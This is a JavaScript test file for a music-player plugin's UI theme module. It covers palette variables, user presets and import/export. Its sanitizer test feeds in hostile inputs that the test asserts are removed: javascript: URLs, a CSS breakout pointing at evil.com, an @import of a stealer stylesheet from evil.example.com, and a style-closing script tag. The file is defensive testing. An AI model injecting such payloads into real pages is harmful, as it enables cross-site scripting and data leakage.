import assert from 'node:assert/strict';
import fs from 'node:fs';
import path from 'node:path';
import test from 'node:test';
import vm from 'node:vm';
import { fileURLToPath } from 'node:url';

const root = path.resolve(path.dirname(fileURLToPath(import.meta.url)), '..');
const source = fs.readFileSync(path.join(root, 'index.js'), 'utf8');

function loadUiThemeModule() {
    const flStart = source.indexOf('const DEFAULT_FLOATING_LYRICS_STYLE');
    const flEnd = source.indexOf('function currentFloatingLyricsUserPresets');
    const uiStart = source.indexOf('const DEFAULT_UI_THEME_STYLE');
    const uiEnd = source.indexOf('function currentUiUserPresets');
    assert.ok(flStart > 0 && flEnd > flStart, 'floating lyrics helpers slice not found');
    assert.ok(uiStart > 0 && uiEnd > uiStart, 'ui theme helpers slice not found');

    const context = vm.createContext({ URL });
    vm.runInContext(
        `${source.slice(flStart, flEnd)}
        ${source.slice(uiStart, uiEnd)}
        this.api = {
            DEFAULT_UI_THEME_STYLE,
            UI_THEME_STYLE_PRESETS,
            UI_THEME_PRESET_FORMAT,
            isUserUiPresetId,
            sanitizeUiWallpaperUrl,
            sanitizeUiCustomCss,
            normalizeUiThemeStyle,
            uiThemeStyleSnapshot,
            uiThemeStylesMatch,
            buildUiThemePresetSwatch,
            computeUiThemeCssVars,
            normalizeUiUserPresets,
            parseImportedUiPresets,
        };`,
        context,
    );
    return context.api;
}

test('derives complete light and dark UI CSS palettes and window styling variables', () => {
    const api = loadUiThemeModule();

    const light = api.computeUiThemeCssVars({ preset: 'apple-light' });
    assert.equal(light.isDark, false);
    assert.equal(light.vars['--nmc-rose'], '#fa233b');
    assert.equal(light.vars['--nmc-ink-fg'], '#ffffff');
    assert.equal(light.vars['--nmc-win-radius'], '24px');

    const spotifyPreset = api.UI_THEME_STYLE_PRESETS.find(item => item.id === 'spotify');
    const dark = api.computeUiThemeCssVars({
        ...api.DEFAULT_UI_THEME_STYLE,
        ...spotifyPreset.patch,
        preset: 'spotify',
        wallpaperUrl: 'https://images.example.com/cover.webp',
    });
    assert.equal(dark.isDark, true);
    assert.equal(dark.vars['--nmc-rose'], '#1ed760');
    assert.equal(dark.vars['--nmc-ink-fg'], '#151517');
    assert.match(dark.vars['--nmc-win-bg'], /url\("https:\/\/images\.example\.com\/cover\.webp"\)/);
    assert.equal(dark.vars['--nmc-win-radius'], '20px');
    assert.equal(dark.vars['--nmc-disc-radius'], '16px');
});

test('sanitizes wallpaper URLs and custom CSS against XSS, breakout, and @import exfiltration', () => {
    const api = loadUiThemeModule();

    assert.equal(api.sanitizeUiWallpaperUrl('https://cdn.example.com/bg.png'), 'https://cdn.example.com/bg.png');
    assert.equal(api.sanitizeUiWallpaperUrl('/backgrounds/tavern.jpg'), '/backgrounds/tavern.jpg');
    assert.equal(
        api.sanitizeUiWallpaperUrl('data:image/webp;base64,UklGRhIAAABXRUJQVlA4TAYAAAAvAAAAAAfQ//73v/+BiOh/AAA='),
        'data:image/webp;base64,UklGRhIAAABXRUJQVlA4TAYAAAAvAAAAAAfQ//73v/+BiOh/AAA=',
    );
    assert.equal(api.sanitizeUiWallpaperUrl('javascript:alert(1)'), '');
    assert.equal(api.sanitizeUiWallpaperUrl('data:image/svg+xml;base64,PHN2Zz4='), '');
    assert.equal(api.sanitizeUiWallpaperUrl('https://evil.com/x.png");background:url("https://leak'), '');
    assert.equal(api.sanitizeUiWallpaperUrl('http://public-evil.example.com/track.png'), '');

    const safeCss = api.sanitizeUiCustomCss(`
        @import url("https://evil.example.com/steal.css");
        </style><script>alert(1)</script>
        .nmcnative-disc { border-radius: 50%; width: expression(alert(1)); background: url(javascript:evil); }
    `);
    assert.equal(safeCss.includes('@import'), false);
    assert.equal(safeCss.includes('</style'), false);
    assert.equal(safeCss.includes('expression('), false);
    assert.equal(safeCss.includes('javascript:'), false);
    assert.match(safeCss, /border-radius:\s*50%/);
});

test('saves, compares, deduplicates, and imports/exports user UI theme presets', () => {
    const api = loadUiThemeModule();

    const sakuraStyle = api.normalizeUiThemeStyle({
        preset: 'user-ui-sakura01',
        accentColor: '#ec4899',
        bgColor: '#fff4f8',
        inkColor: '#2d1a24',
        bgOpacity: 82,
        backdropBlur: 28,
        borderRadius: 28,
        fontPreset: 'kai',
        syncFloatingBall: true,
        applyToDocked: true,
        customCss: '.nmcnative-disc { border-radius: 50%; }',
    });
    assert.equal(api.isUserUiPresetId(sakuraStyle.preset), true);

    const presets = api.normalizeUiUserPresets([
        { id: 'user-ui-sakura01', name: '樱花黑胶', style: sakuraStyle },
        { id: 'user-ui-sakura01', name: '樱花黑胶', style: { accentColor: '#38bdf8', bgColor: '#0f172a' } },
    ]);
    assert.equal(presets.length, 2);
    assert.notEqual(presets[0].id, presets[1].id);
    assert.equal(presets[0].name, '樱花黑胶');
    assert.equal(presets[1].name, '樱花黑胶 (2)');
    assert.equal(api.uiThemeStylesMatch(sakuraStyle, presets[0].style), true);
    assert.equal(api.uiThemeStylesMatch({ ...sakuraStyle, borderRadius: 12 }, presets[0].style), false);
    assert.match(api.buildUiThemePresetSwatch(presets[0].style), /#ec4899.*#fff4f8/);

    const payload = JSON.stringify({
        format: api.UI_THEME_PRESET_FORMAT,
        version: 1,
        presets: [{ name: '樱花黑胶', style: presets[0].style }],
    });
    const imported = api.parseImportedUiPresets(payload, [presets[0]]);
    assert.equal(imported.imported.length, 1);
    assert.equal(imported.imported[0].name, '樱花黑胶 (2)');
    assert.equal(imported.imported[0].style.borderRadius, 28);
    assert.equal(imported.imported[0].style.applyToDocked, true);

    assert.throws(
        () => api.parseImportedUiPresets(JSON.stringify({ format: 'nmc-floating-lyrics-presets', presets: [] }), []),
        /不是本插件的界面主题美化方案文件/,
    );
});
